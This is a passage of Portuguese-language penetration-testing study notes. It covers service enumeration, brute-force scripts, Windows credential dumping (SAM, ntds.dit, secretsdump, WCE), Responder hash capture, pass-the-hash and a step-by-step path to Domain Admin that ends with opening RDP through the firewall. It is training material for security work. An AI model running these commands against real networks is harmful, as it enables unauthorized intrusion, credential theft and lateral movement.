tcp.send("HELP\r\n".encode())
tcp.send("PWD \r\n".encode())
cmd = tcp.recv(2048)
print(cmd)
```

## NetBIOS / SMB

Serviço que permite compartilhamentos de arquivos e diretórios.

### Importante

| Serviços                                    | Descrição                                                     |
|---------------------------------------------|---------------------------------------------------------------|
|NetBIOS - Network Basic Input Output System |139(TCP) apenas hosts mais antigos usam essa porta             |
|SMB - Server Message Block                  |445(TCP)                                                       |
|Null Session                                 |Sessão criada sem autenticação de usuário e senha (nulos)      |
|IPC$(Inter-Process Communication)            |Permite que usuários anônimos executem determinadas atividades |

### Através do Windows

Após se conectar ao terminal.

**Mostrar estatísticas do protocolo, utilizando NetBIOS sobre TCP IP:**
```bash
nbtstat
```

**Mostrar informações sobre a máquina, qual grupo e nome da máquina:**
```bash
nbtstat -A ip
```

**Visualizar informações com determinadas máquinas/outras máquinas e o que está compartilhando:**
```bash
net view \\ip
```

**Estabelecer uma sessão nula com essa máquina (null session):**
```bash
net use \\ip "" /u:""
```

**Como acessar compartilhamentos:**
```bash
net use h: \\ip\diretorio

h:
```

**Desmontar compartilhamento:**
```bash
net use h: /delete
net use \\ip /delete
```

### Brute Force - Prompt do Windows

**Criar uma lista de senhas.txt com notepad.**

**Usando for para carregar a wordlist:**
```bash
for /f %i in (senhas.txt) do net use \\ip %i /u:user
```

**Agora com usuários:**
Importante agora colocar assim no notepad:
```text
user senha
user senha

# usando usuário espaço senha
```

E seguir:
```bash
for /f "tokens=1,2" %i in (senhas.txt) do net use \\ip %j /u:%i
```

**Erro que pode acontecer:**
Ao longo do tempo software atualiza e ao usar o SMB.

**Normal:**
```bash
smbclient -L \\ip -N
```

**Alteração para uma versão antiga:**
```bash
smbclient -L \\ip -N --option='client min protocol=NT1'
```

### Através do Linux

Pode usar nbtscan:
```bash
nbtscan -r 192.168.1.0/24
```

Agora pode usar o SMBClient:
```bash
smbclient -L \\192.168.1.1 -N
```

**Passar usuário:**
```bash
smbclient -L \\192.168.1.1 -N -U user
```

**Pode conectar direto no diretório, passar a barra normal // para conectar diretório:**
```bash
smbclient //192.168.1.1/DIRETORIO -N
```

### RPCCLIENT

**Para usar e conectar:**
```bash
rpcclient -U "" -N 192.168.1.1
```

**Enumera todos os usuários do sistema:**
```bash
rpcclient $> enumdomusers
```

**Informações sobre um determinado usuário (ex: root):**
```bash
rpcclient $> queryuser root
```

### ENUM4LINUX

Ferramenta para automatizar processo de enumeração:
```bash
enum4linux -a ip
```

### NMAP - Script para Enumeração

**Como fazer:**
```bash
nmap -v --script=nomedoscript ip
```

**Detectar o sistema OS:**
```bash
nmap -v --script=smb-os-discovery ip
```

**Rodar vários scripts:**
```bash
nmap -v --script=smb* ip
```

## POP3 - Porta 110

**Buscar por hosts que tenham a porta 110 aberta com nmap:**
```bash
nmap --open -sS -p 110 -Pn 192.168.1.1-254
```

**Conectar usando nc:**
```bash
nc -v ip 110
```

**Forma de passar ou tentar:**
```bash
USER nome
PASS senha

STAT  # Mostra o status das mensagens
LIST  # Listar as mensagens

RETR 1  # Primeira mensagem
```

## SMTP - Porta 25

**Buscar por hosts que tenham a porta 25 aberta com nmap:**
```bash
nmap --open -sS -p 25 -Pn 192.168.1.1/24
```

**Conectar usando nc:**
```bash
nc -v ip 25
```

**Usando quando conectar:**
```bash
HELO de

EHLO de
```

### SMTP - Script Python

```python
#!/usr/bin/python3

import socket,sys

tcp = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
tcp.connect((sys.argv[1],25))
banner = tcp.recv(1024)

tcp.send(("VRFY "+sys.argv[2]+"\r\n").encode())
user = tcp.recv(1024)
print(user)
```

### SMTP - Script Python Brute Force

```python
#!/usr/bin/python3

import socket
import sys
import re

if len(sys.argv) != 2:
    print(f"Uso: {sys.argv[0]} <IP-alvo>")
    sys.exit(1)

try:
    with open("lista.txt") as file:
        for linha in file:
            linha = linha.strip()
            tcp = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            tcp.settimeout(5)
            try:
                tcp.connect((sys.argv[1], 25))
                banner = tcp.recv(1024).decode(errors="ignore")

                tcp.sendall(f"VRFY {linha}\r\n".encode())
                user = tcp.recv(1024).decode(errors="ignore")

                if re.search(r"^252", user):
                    print(f"[+] Usuário encontrado: {linha} => {user.strip()}")
            except Exception as e:
                print(f"[-] Erro ao verificar {linha}: {e}")
            finally:
                tcp.close()
except FileNotFoundError:
    print("[-] Arquivo 'lista.txt' não encontrado.")
```

## TELNET - Porta 23

**Identificar o aparelho e credenciais.**

Testar autenticação padrão.

**Onde conseguir:**
- https://cirt.net/passwords
- https://datarecovery.com/rd/default-passwords/
- Consultar o manual

**Buscar por hosts que tenham a porta 23 aberta com nmap:**
```bash
nmap --open -sS -p 23 -Pn 192.168.1.1/24
```

**Para conectar:**
```bash
telnet ip
```

## Protocolos Seguros e Inseguros

## SSH - Porta 22

**Buscar por hosts que tenham a porta 22 aberta com nmap:**
```bash
nmap --open -sS -p 22 -Pn 192.168.1.1/24
```

### Ordem de Execução

1. **Tentar obter o Banner Grabbing do servidor junto com a versão:**
```bash
nc ip 22
```

2. **Identificar possíveis métodos de autenticação que estão sendo usados:**
```bash
ssh -v ip
```
Vai mostrar todo o processo de conexão.
Caso mostre password, aí sim continue. Caso não... é melhor parar.

## NFS - Porta 2049/tcp

Normalmente é um protocolo para compartilhamento de arquivo no Linux.

```bash
nmap --open -sS -p 2049 -Pn 192.168.1.1/24
```

**Ver versões que suporta:**
```bash
rpcinfo -p ip | grep nfs
```

**Para ver mais detalhes do host e o que pode ser montado:**
```bash
showmount -e ip
```

**Como montar:**
```bash
mount -t nfs -o nfsvers=2 ip:/diretorio /ondemontar
```

## SNMP - Porta 161 UDP

### Simple Network Management Protocol

É um protocolo para gerenciamento de dispositivos na rede.

| IMPORTANTE                        | DESCRIÇÃO                                                        |
|-----------------------------------|------------------------------------------------------------------|
| SNMP                              | 161 (UDP)                                                        |
| OID - Object Identifier          | Código utilizado para identificar os objetos                     |
| MIB - Management Information Base | Base contendo informações relacionadas ao gerenciamento de redes |
| Community                         | Valor utilizado entre as partes SNMP para troca de informações   |

### Nível de Acesso (Community)
- **RO - Read Only:** Acesso de leitura
- **RW - Read Write:** Acesso de leitura / escrita

### Exemplos

| VALORES MIBS          | DESCRIÇÃO            |
|-----------------------|----------------------|
| 1.3.6.1.2.1.25.1.6.0  | PROCESSOS DO SISTEMA |
| 1.3.6.1.4.1.77.1.2.25 | CONTAS DE USUÁRIOS   |
| 1.3.6.1.2.6.13.1.3    | PORTAS TCP           |

### Sites para Consultar MIBs

- https://www.alvestrand.no/objectid/1.3.6.1.2.1.html
- https://oid-base.com/

### Community

| COMMUNITY | COMMUNITY |
|-----------|-----------|
| public    | manager   |
| private   | access    |
| cisco     | secret    |

### Como Enumerar na Rede com NMAP ou ONESIXONE

**NMAP:**
```bash
nmap -sVU -p161 -Pn ip
```

**ONESIXONE:**
```bash
onesixtyone -c arquivo.txt 192.168.1.1/24
```

### Como Enumerar Algum Host / Descobrir Informações

```bash
snmpwalk -c public -v1 ip 1.3.6.1.4.1.77.1.2.25
```

Caso não usar o MIBs ele vai fazer a busca completa.

Após instalar o snmp-mibs-downloader seguir para configurar:
```bash
echo "" > /etc/snmp/snmp.conf
```

Se atentar à community sempre.

### Modificação com SNMP

```bash
snmp-check ip
```

**Como alterar dados:**
(Em desenvolvimento)

## MySQL - Porta 3306

Caso encontre a porta `3306` no nmap open, usando MySQL, tentar autenticar via padrão.

**Para conectar pode-se usar o próprio utilitário MySQL:**
```bash
mysql -h ip -u user
```

Tentar usar padrões: mysql, root, admin etc.

# Anotações de Pentest - Guia Completo

## Análise de Vulnerabilidades

### Fase de Análise de Vulnerabilidades

Durante o processo de um pentest chegaremos à fase de análise de vulnerabilidades, ou melhor dizendo, fase onde devemos procurar por possíveis vulnerabilidades existentes no ambiente testado.

As vulnerabilidades podem aparecer em vários locais: em aplicações, software, sistema operacional, serviços, configurações, comunicação, ou seja, não existe uma receita de bolo, mas existe um **processo**.

Seguindo nosso método de trabalho:

- **Information Gathering** | Coleta de Informações
- **Scanning** | Varredura
- **Enumeration** | Enumeração
- **Vulnerability Analysis** | Análise de Vulnerabilidades

**Objetivo:** Buscar vulnerabilidades e possíveis aberturas (óbvio).

### Processo

Para realizar o processo de análise de vulnerabilidades de forma manual, recomendo utilizar o seguinte processo:

1. Identificar o possível OS
2. Identificar a possível versão do software/aplicação/sistema
3. Buscar por vulnerabilidades conhecidas
4. Tentar identificar vulnerabilidades ainda não conhecidas
5. Se possível, tentar outros tipos de ataques (exemplo: Brute Force)

### Bases de Dados de Vulnerabilidades e Exploits

- https://www.exploit-db.com/
- https://www.securityfocus.com/vulnerabilities/
- https://www.cvedetails.com/
- https://nvd.nist.gov/vuln/search
- https://www.rapid7.com/db/?q=&type=
- https://www.packetstormsecurity.com/files/tags/exploit/

**searchsploit** - utilitário para busca de exploits (exploit-db)

### Scanners de Vulnerabilidades

São ferramentas capazes de automatizar o processo de descoberta de vulnerabilidades:

- **Nessus** (comercial, versão básica free)
- **Qualys** (comercial)
- **OpenVAS** (Open Source)

### Como Funciona?

Um bom scanner de vulnerabilidades vai tentar automatizar o processo da seguinte forma:

1. Tenta identificar se o host está ativo
2. Realiza um portscan
3. Tenta identificar o sistema operacional
4. Tenta identificar os serviços encontrados
5. Faz a verificação de vulnerabilidades de acordo com sua base de vulnerabilidades

### Vantagens x Desvantagens

#### Vantagens

- Analisa uma grande quantidade de vulnerabilidades conhecidas em pouco tempo em diversos hosts simultaneamente
- Ajuda a realizar gerenciamento de patches
- Pode ser usado para ajudar em processos de auditoria e compliance

#### Desvantagens

- Pode gerar vários falsos positivos (informa que existe uma vulnerabilidade onde não existe)
- Gera falsos negativos (não detecta uma vulnerabilidade existente)
- Consome poder computacional
- Gera bastante ruído na rede/host

#### PONTOS IMPORTANTES

**CASO NÃO APAREÇA UMA VERSÃO OU NÃO SAIBA A VERSÃO EXATA DO SERVIÇO, DEVE-SE ANALISAR OUTRAS VERSÕES, VERSÃO DO SISTEMA E TENTAR BATER COM A VERSÃO DO SERVIÇO QUE ESTÁ RODANDO**

#### COMPLIANCE PCI-DSS

**DOCUMENTOS PCI-DSS**
https://www.pcisecuritystandards.org/document_library/?category=pcidss&subcategory=pcidss_supporting#results

## NMAP NSE

### Como Usar para Obter e Identificar Vulnerabilidades de Segurança

**Lista scripts disponíveis no NMAP:**

```bash
cd /usr/share/nmap/scripts
```

```bash
grep "" script.db
```

**Como usar:**

```bash
nmap -p(não obrigatório) --script nome -Pn(para não pingar) ip 
```

**Modo de uso do scripts (verificar no próprio script):**

```bash
nmap -p(não obrigatório) --script nome --script-args cmd="ls -a"(exemplo) -Pn(para não pingar) ip
```

## METASPLOIT-FRAMEWORK

### Base de Dados

Ver os hosts e as portas dos hosts:

```bash
msf6 > services
```

Lista serviços com as determinadas portas:

```bash
msf6 > services -p 21
```

Escaneamento com nmap para armazenar tudo na base de dados:

```bash
msf6 > db_nmap -v --open -sV -Pn ip
```

Possível usar o nmap da forma convencional e importar para o metasploit:

```bash
nmap -v --open -sV ip -oX(output tipo XML) /opt/host4.xml
```

**Importa arquivo para MSF:**

```bash
msf6 > db_import /opt/host4.xml(nome do arquivo)
```

**Identificar vulnerabilidades nos hosts:**

```bash
msf6 > vulns
```

### Brute Force

**Usar com SSH:**

```bash
msf6 > search type:auxiliary ssh(buscar por auxiliar e ssh)
```

```bash
msf6 > use nome do módulo
```

**Listar sessions:**

```bash
msf6 > sessions
```

**Acessar:**

```bash
msf6 > sessions -i 1
```

### Levantamento de Informações

Varrer a rede atrás de portas abertas:

```bash
msf6 auxiliary > db_nmap -p port,port --open -Pn -sS ip/24
```

**Pegar os IP listados e por em ação:**

```bash
msf6 auxiliary > services -p 445 --rhosts
```

Adicionar nome do servidor ou informações:

```bash
msf6 auxiliary > host -i "" ip
```

**BOAS PRÁTICAS:** não saia usando todos os módulos ou exploit em um determinado alvo, para evitar detecção ou derrubar o alvo sem querer. O ideal é sempre usar os que você sabe que é o certo.

Buscar pelo certo e você deve verificar:

```bash
msf6 > search type:exploit fullname:"Nome ex('Samba 3.0.2')"
```

### Explorando Vulnerabilidades no Linux

### Tipos de Payloads

- `windows/x64/meterpreter/reverse_tcp`
- `windows/shell_bind_tcp`
- `windows/adduser`
- `linux/x86/adduser`
- `linux/x86/shell/reverse_tcp`
- `bsd/x64/shell_bind_ipv6_tcp`
- `android/meterpreter/reverse_https`
- `php/meterpreter/reverse_tcp`
- `windows/x64/vncinject/reverse_tcp`

### Mindset: Pentester

Forma correta de varrer e encontrar. Parte vai ser usando metasploit e pesquisa manual.

**No metasploit:**

```bash
msf5 > db_nmap --open -Pn -sV IP
```

Tentar identificar os serviços e tentar buscar uma possível vulnerabilidade conhecida.

Ir no navegador e colocar o IP com porta e ver o que tem rodando lá.
EX: `ip:port`

Procurar por exploit referente ao serviço que está rodando:

```bash
msf5 > search nome
```

## Hashes e Senhas

### O que é um Hash

**MD5:**
```
1a79a4d60de6718e8e5b326e338ae533
```

**SHA 256:**
```
50d858e8b2eea2252ceba7f388e4ac0cb37ce8fbc9f9f68ccaf41f1d1fa1be2c
```

Os hashes sempre terão um tamanho fixo! Não importa o tamanho da entrada, pode ser 123 ou 123456789, a saída sempre será a mesma com um total de hashes igual a outros, o que muda são os caracteres.

Pode-se usar tanto para integridade de arquivos quanto para autenticação.

**Transformar algo em hash:**

```bash
echo -n "Algo" | md5sum
```

Não é possível reverter/decodificar o MD5 ou qualquer outro hash para o original.

### One Way x Two Way

#### One Way (Mão Única)

- Hash é uma função One Way (mão única)
- Não é possível reverter o valor gerado para obter os dados originais
- Exemplo: Ao aplicar SHA-256 ou MD5 em uma senha, você obtém uma representação criptográfica irreversível
- Usado em senhas, verificação de integridade de arquivos, etc.

**Exemplo:**
`senha123` → `ef92b778bafe771e89245b89ecbc08a44a4e166c06659911881f383d4473e94f`

Você não consegue obter `senha123` a partir do hash acima (a não ser por força bruta ou ataque de dicionário, se a senha for fraca).

#### Two Way (Mão Dupla)

- Criptografia é Two Way (mão dupla)
- Os dados são codificados e depois podem ser decodificados com a chave correta
- Exemplo: AES, RSA, etc.
- Usado quando é necessário recuperar os dados originais (como em mensagens, arquivos, tokens, etc.)

**Exemplo:**
Criptografar o texto `mensagem` com uma chave resulta em conteúdo ilegível, mas com a chave correta é possível recuperar o texto original.

### Resumo

| Tipo        | Pode reverter? | Exemplo comum       | Uso principal                   |
|-------------|----------------|---------------------|--------------------------------|
| One Way     | Não            | Hash (MD5, SHA-256) | Armazenamento de senhas        |
| Two Way     | Sim            | Criptografia (AES)  | Proteção de dados recuperáveis |

### Trabalhando com Hashes em Python

**Hash:**

```python
import hashlib
text = "pentest"
hashlib.md5(text).hexdigest()
```

**Base64 - Encode:**

```python
import base64
text = "pentest"
base64.b64encode(text)
```

**Base64 - Decode:**

```python
import base64
text = "pentest"
base64.b64decode(text)
```

### Identificando Hashes - Linux

**Ferramentas:**

**HashID:**
```bash
hashid #e o hash
```

**Hash-identifier:**
```bash
hash-identifier #e o hash
```

### Estudo Técnico: Atacando e Descobrindo Hashes

**Alguns sites para decrypt hashes:**

- https://hashes.com/en/decrypt/hash
- https://md5decrypt.net

**Como é descoberto?**
Possuem um banco de dados com vários hashes de senhas. Ao usuário inserir o hash, ele tenta comparar com um dos hashes do banco de dados para mostrar as senhas correspondentes.

### Senhas

Servem para garantir a confidencialidade dos sistemas, permitindo apenas usuários autorizados acessarem um determinado sistema, servidor ou aplicação.

### Quais os Problemas?

| Problemas com o usuário            | Problemas com a tecnologia          |
|------------------------------------|-------------------------------------|
| Não alterar senhas default        | Permitir uso de senhas fracas       |
| Uso de senhas fracas              | Permitir reuso de senhas            |
| Reuso de senhas                   | Falta de controle contra brute force |
| Armazenamento de senha inseguro   | Vulnerabilidades no sistema         |
| Senhas baseadas em gostos pessoais |                                    |

> "Obter senhas e hashes durante um serviço de pentest nos possibilita atingir novos sistemas, serviços e acessos com níveis de privilégios maiores."

### Senhas: Em Sistemas Linux

#### Usando o John the Ripper

**Quebrando hashes com o John the Ripper:**

Para realizar a quebra de senhas em um sistema Linux, é necessário obter dois arquivos da máquina alvo:

- `/etc/passwd`
- `/etc/shadow`

Esses arquivos contêm as informações dos usuários e os hashes das senhas, respectivamente.

Após copiá-los para sua máquina local, combine os dois arquivos usando o comando `unshadow`, que os transforma em um formato legível pelo John:

```bash
unshadow passwd shadow > hashes
```

#### Descobrindo Senhas Linux com Python

**Tarefa:**

```python
import crypt
salt = "ddD3DFds"
senha = "123"
crypt.crypt(senha, salt)
```

Em vez de testar uma única senha por vez, a ideia é usar uma lista de arquivos como entrada, onde o conteúdo de cada arquivo será tratado como uma possível senha.

O processo funcionaria assim:

1. Ler o conteúdo de cada arquivo da lista (por exemplo, arquivos `.txt` em um diretório)
2. Aplicar a função de hash ao conteúdo do arquivo
3. Comparar o hash gerado com o hash alvo
4. Se houver correspondência, o conteúdo do arquivo é a senha correta

## Hashes e Senhas em Sistemas Windows

### SAM - Security Account Manager (Windows)

- Armazena as contas de usuários
- `%SystemRoot%/system32/config/sam`

### NTDS.DIT (Windows Server / Active Directory)

- Armazena dados do AD incluindo as contas de usuários
- `%SystemRoot%/ntds/ntds.dit` ← Bloqueado em execução

### SYSTEM ← Bloqueado em Execução

- Arquivo do sistema necessário para decriptar o SAM/NTDS.DIT
- `%SystemRoot%/system32/config/system`

### Soluções

**Localmente:**
Acesso físico ao computador? Realizar boot com live CD e capturar arquivos.

**Remotamente:**
- `C:\Windows\repair` (apenas sistemas antigos como XP/2003)
- Salvar direto no registro do Windows (desde versões antigas às versões recentes) ← Ex: `reg save hklm\sam`
- Cópia sombra do volume (versões mais recentes) ← Ex: `vssadmin`

### Ataques

- Obter os arquivos e usá-los para obter os hashes
- Tentar descobrir os hashes obtidos

### Outras Técnicas

- **Senhas em memória/cache** - Utilizar técnicas para obter senhas em cache ou memória do sistema
- **Pass The Hash** - Técnica para utilizar um hash sem precisar quebrá-lo
- **Captura de hashes na rede**

### Exemplo de Hashes no Windows

```
Usuário      - ID -      LM (LAN MANAGER)         -      NTLM (NT LAN MANAGER)
Administrador:500:aad3b435b51404eeaad3b435b51404ee:ae4b9891ebd7e330df8bbfe73d5e5e08:::
Convidado:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
HelpAssistant:1000:53400e6be3b44a7f1ae7c89da5d20c6e3:389b28049ba082c4a57c336976f3f520:::
rafaela:1005:aad3b435b51404eeaad3b435b51404ee:ee8ba375ac2b804683ab960dad19581e:::
```

`aad3b435b51404eeaad3b435b51404ee == vazio` (significa que não está usando LM)

### Sistemas Windows - Antigos

Obter usuários pelo registro do Windows:

```bash
reg /?
```

```bash
reg save hklm\sam samOK
```

```bash
reg save hklm\system systemOK
```

Dar um dump em sam e system:

**Samdump2:**
```bash
samdump2 systemOK samOK
```

**Impacket-Secretsdump:**
```bash
impacket-secretsdump systemOK samOK
```

### Sistemas Windows - Recentes

Usar metasploit com meterpreter:

```bash
search uac
show options
```

Ou entrar no cmd como admin:

```bash
reg save hklm\sam samOK
```

```bash
reg save hklm\system systemOK
```

### Sistemas Windows - Servidores com Active Directory (AD)

O diretório é um pouco diferente:

`C:\Windows\NTDS\ntds.dit`

Fazer uma cópia sombra de volume:

```bash
vssadmin list volumes
```

```bash
vssadmin create shadow /for=c:
```

```bash
copy \\dir\ nome_da_copia
```

Ao pegar o ntds.dit, tem que pegar o system também.

**Quebrando os hashes do Windows:**

```bash
john --format=nt --wordlist=/usr/share/wordlists/rockyou.txt nome
```

### Obter Senhas Diretamente do Cache e da Memória

#### Shell Através de Credenciais

**No metasploit:**

```bash
search psexec
windows/smb/psexec
show options
```

**Upload do WCE:**

```bash
upload /usr/share/windows-resources/wce/wce64.exe c:
wce64.exe -w # para obter senha em texto claro
```

**xfreerdp:**

Tentar se conectar com RDP no servidor Windows, tela GUI:

```bash
xfreerdp /u:user /p:pass /v:IP
```

### Pass The Hash

Essa técnica permite você usar o hash como senha. Ao invés de quebrar, basta usar o hash que você conseguiu.

**pth-winexe:**

Esse programa permite você passar o hash ao invés da senha em texto claro:

```bash
pth-winexe -U user%pass //ip cmd.exe(o que quer executar)
```

### Swiss Army Knife Para Pentest em Redes - Windows

**Crackmapexec:**

```bash
apt install crackmapexec
# Dentro da rede
crackmapexec smb ip # Host da empresa/já dentro
```

### Captura de Hash e Credenciais na Rede

#### Como funciona?

- **NBT-NS** - NetBIOS NAME Service
- **LLMNR** - Link-Local Multicast Name Resolution
- **mDNS** - Multicast Domain Name System

#### Simulação de Ataque com Responder (Name Resolution Poisoning)

```plaintext
     [HOST1]
        |
        | --> Quem é server01?
        v
      [DNS]
        |
        | --> Não sei quem é (server01)
        |
        v
Broadcast: "Tem algum server01 aí?"
        |
        |-------------------------------------------|
        |                                           |
        v                                           v
    [Máquinas na rede]                    [Pentester com Responder]
                                                    |
                                                    | --> Eu sou o server01!
                                                    | --> Me envie as credenciais
                                                    v
                                         [Captura de hashes ou autenticação]
```

**Descrição do fluxo:**

1. **HOST1** tenta resolver o nome `server01`
2. Consulta o **DNS**, que **não sabe** quem é `server01`
3. O sistema então faz um **broadcast na rede**: "Tem algum `server01` aí?"
4. O atacante, com a ferramenta **Responder**, responde falsamente: **"Eu sou o server01!"**
5. **HOST1** acredita e envia tentativa de autenticação — e o atacante pode capturar o **hash da senha** ou até autenticar diretamente

#### Defesa:

- Desativar **LLMNR** e **NetBIOS** em estações e servidores
- Configurar corretamente o **DNS** para evitar falhas de resolução
- Utilizar **monitoramento de tráfego** para detectar comportamentos suspeitos
- Aplicar segmentação de rede e controle de broadcast

**Ferramenta Responder:**

```bash
responder -I eth0 -Prv
```

Isso vai capturar credenciais como hash na rede.

## Pentest Interno - Do Zero a Domain Admin

### Pentest Interno - Do ZDA - Part 1: Recon Identificando Escopo

Em ambientes modernos deve-se focar em um escopo. Por exemplo: você entra no sistema, mas a rede é gigantesca e provavelmente você se perde, então deve seguir um caminho em um curto período de tempo para evitar certas descobertas.

1. Abrir um bloco de notas para ir fazendo um rascunho de coisas encontradas

2. Usar o nmap para descobrir portas abertas na rede:

```bash
nmap --open -v -sS -p 445 -Pn ip/24 -oG smb.txt
# --open Portas abertas | -sS Syn Scan | -p 445 é SMB ativo | -oG smb.txt Cria e salva a saída, G grep

cat smb.txt | grep "up" | cut -d " " -f 2 > targets
```

3. Agora que já foi filtrado de uma forma bem rápida em poucos minutos, pode usar o canivete suíço **crackmapexec**:

```bash
crackmapexec smb targets
```

Após descobrir, organizá-los.

4. Fazer um escaneamento básico nos hosts para ter certeza, validar:

```bash
nmap --open -v -sS -Pn ip
```

### Pentest Interno - Do ZDA - Part 2: Capturando Hashes via NBT-NS / LLMNR

Configure o `responder` para limitar a captura a determinados IPs. Deixar capturando na rede hash, senhas, users e outras informações que podem ser úteis.

Usar Responder para efetuar a captura de hash:

```bash
responder -I eth0 -Prv 
```

Depois quebrar o hash com hashcat ou john:

```bash
hashcat -h
# mostra todos os tipos de ataques possíveis
hashcat -m 5600 hash /usr/share/wordlists/rockyou.txt --force
```

Armazenar no bloco.

Pesquisa DNS para resolver o nome de endereço IP, usa o IP e coloca o IP novamente para DNS:

```bash
host ip ip
```

Pegar os IPs e tentar alguma vulnerabilidade nos hosts, ou tentar usar o responder para um determinado IP (no respondTo= IPs ex: ip, ip).

### Pentest Interno - Do ZDA - Part 3: Validando as Credenciais Obtidas

Após ver as credenciais obtidas, deve validar que nível de acesso conseguimos ter, novos hosts, novas credenciais e assim por diante.

1. Primeira coisa seria fazer uma enumeração usando `smbclient`:

```bash
smbclient -L \\ip
```

Dessa forma não será obtido nenhum resultado:

```bash
smbclient -L \\ip -u user
```

Nem assim, por quê? Porque ele está em um domínio, então no caso seria passar o domínio:

```bash
smbclient -L \\ip -W dominio
```

E assim é possível mapear os hosts, verificar se com esse user é possível acessar outros hosts.

Outra maneira seria usar o canivete suíço crackmapexec, criar um arquivo com os IPs/hosts:

```bash
crackmapexec smb hosts -d dominio -U user -p 'pass'
```

Dessa forma, deixar executando nos hosts. Um teste legal para fazer de uma forma automatizada seria deixar executando em uma lista de hosts.

Quando ele mostra `(pwn3d!)` em amarelo, significa que você tem acesso de usar comandos.

Pode tentar se conectar:

```bash
smbclient \\ip/ADMIN$ -U user -W dominio
```

Após, pode-se usar um psexec para tentar obter uma shell em uma determinada máquina.

**PSEXEC do Metasploit:**

```bash
exploit/windows/smb/psexec
show options
```

**PSEXEC do próprio Kali Linux:**

Esse PS é feito em Python, provavelmente mais fácil de usar:

```bash
locate psexec

/usr/share/doc/python3-impacket/examples/psexec.py

python3 /usr/share/doc/python3-impacket/examples/psexec.py dominio/user:'pass'@host
```

### Pentest Interno - Do ZDA - Part 4: Coletando Informações do Servidor AD

Usando as credenciais válidas:

```bash
rpcclient -W dominio -U user ip(ip do servidor)

enumdomusers
# mostra os usuários

getusername
# Informações do usuário

queryuser rid
# Informações sobre o usuário com rid
```

Precisa descobrir quais os usuários têm permissões administrativas:

```bash
enumdomgroups
# mostra os grupos

querygroup rid
# informações do grupo

querygroupmem rid
# para ver os membros desse grupo

queryuser rid
# informações de membros que fazem parte do grupo admin (domain admin)
```

No caso, precisa buscar informações sobre o domain admin, como hash e outras coisas. Essa técnica funciona para qualquer usuário que esteja nesse domínio.

### Pentest Interno - Do ZDA - Part 5: Conseguindo Domain Admin

Com acesso à máquina de um membro mais baixo (nem tanto), pesquisar informações dentro da máquina para verificar informações sobre o alvo.

Usar o `impacket-secretsdump`:

```bash
impacket-secretsdump dominio/user:'pass'@ip(maquina do user)
```

Outro vetor seria se você já tem acesso à máquina, por exemplo, com meterpreter do metasploit, usar mimikatz, kiwi. Para máquinas mais atuais, usar o kiwi do metasploit:

```bash
load kiwi

creds_all
```

**Obs:** caso tenha DCC no hash, seria um domain cached credential.

Ao obter, tentar quebrar o hash com hashcat:

```bash
hashcat -h # para ver as opções
hashcat -m opcao hash(nome do arquivo) wordlist --force
```

Ou usar o John (John The Ripper):

```bash
john --list-formats
```

Validar as credenciais no server:

```bash
smbclient -L \\ip -U user -W dominio

smbclient -L \\ip/ADMIN$ -U user -W dominio
```

### Pentest Interno - Do ZDA - Part 6: Obtendo Acesso ao Servidor

Agora basicamente é repetir o que já foi feito:

```bash
crackmapexec smb ip(ip do servidor) -u user -p 'pass'
```

E agora um psexec:

```bash
python3 /usr/share/doc/python3-impacket/examples/psexec.py dominio/user:'pass'@ipdoservidor
```

Agora com nível superior com AD, ele vai obter senhas e hash para mais acesso. Usar o impacket:

```bash
impacket-secretsdump dominio/user:'pass'@ipdoservidor
```

Ao obter, já pode ir configurando o psexec para obter uma shell via metasploit.

### Pentest Interno - Do ZDA - Part 7: Obtendo COMPLETO Acesso ao Servidor

Melhorando esse acesso para algo mais interessante.

Caso não tenha quebrado o hash da senha do admin, ainda temos um truque na manga: o PASS THE HASH. Isso mesmo, acesso total com apenas o hash:

```bash
python3 /usr/share/doc/python3-impacket/examples/psexec.py Administrador@ipdoservidor -hashes hash
```

PRONTO, estamos dentro.

Outra coisa interessante seria acesso RDP. Para isso, pode usar tanto o acesso admin como usar o crackmapexec:

```bash
crackmapexec smb ipdoservidor -u useradmin -p 'pass' -L
# -L isso lista todos os módulos
```

```bash
crackmapexec smb ipdoservidor -u useradmin -p 'pass' -M rdp -o ACTION=enable
# isso tenta ativar o rdp do user
```

Mas isso aí não é dentro ainda. A porta do RDP deve estar aberta para acessar. A porta 3389 não vai estar aberta.

Para passar isso, deve habilitar a regra para a porta RDP ficar aberta:

```bash
netsh advfirewall firewall add rule name="rdp" protocol=TCP dir=in localport=3389 action=allow
# isso vai habilitar no firewall uma regra que permite entrada de RDP com ação permitir
```

Agora pode usar algum software de acesso remoto como `rdesktop`, `xfreerdp`... entre outros. Ex: `xfreerdp`:

```bash
xfreerdp /u:user /v:servidor
# a senha vai pedir quando acessa a conexão
```

## Ataque em Senhas - Brute Force

Um ataque de brute force ou força bruta tenta descobrir a senha através de tentativa e erro.

### Simulação: Ataque com Wordlist Personalizada

```plaintext
           [JOÃO]
             |
             | --> "Eu amo a Lessy!"
             v
   Palavra-chave emocional identificada
             |
             v
     Criação de Wordlist personalizada
             |
             v
        Wordlist:
        - Tentativa 1: J0@0l
        - Tentativa 2: papagaio
        - Tentativa 3: nublado
        - Tentativa 4: lessy   <-- (baseada na frase "Eu amo a Lessy!")
             |
             v
        [Atacante]
             |
             v
        Tentativas de login
             |
             v
         [Aplicação / Sistema]
             |
             |--> Senhas vazadas (leaks)?
             |--> Credenciais default?
             |--> Existe limite de tentativas?
             |--> Existe bloqueio?
```

**Descrição:**

- Um atacante observa ou descobre que o usuário "JOÃO" tem uma ligação emocional com a palavra "lessy"
- Baseado nisso, constrói uma **wordlist personalizada** com variações e combinações comuns
- Essa wordlist é usada em tentativas de login no sistema alvo
- O sucesso depende da existência de mecanismos de proteção como:
  - Limite de tentativas
  - Bloqueio automático
  - Verificação de credenciais padrão
  - Vazamentos de senhas anteriores

## Ataques em Senhas - Wordlist

Wordlists podem se definir literalmente como uma lista de palavras ou senhas.

A wordlist mais conhecida seria a rockyou. O local:

`/usr/share/wordlists`

Outra ferramenta seria a seclists:
`/usr/share/seclists/Passwords`

Uma forma de automatizar seria um grep nas wordlists para achar as senhas:

```bash
grep -r "pass" *
```

Outra forma seria no velho amigo Google Dorking.

## Ataques em Senhas - Gerando Mutação na Wordlist

### Mutação de Wordlist

Podemos utilizar regras do John para gerar uma mutação na wordlist.

`/etc/john/john.conf`

Wordlist mode rules # local para adicionar regras

```bash
john --wordlist=lista --rules --stdout > mutacao
```

**Exemplos:**

- Ricardo
- 7Rick7
- Roger@10

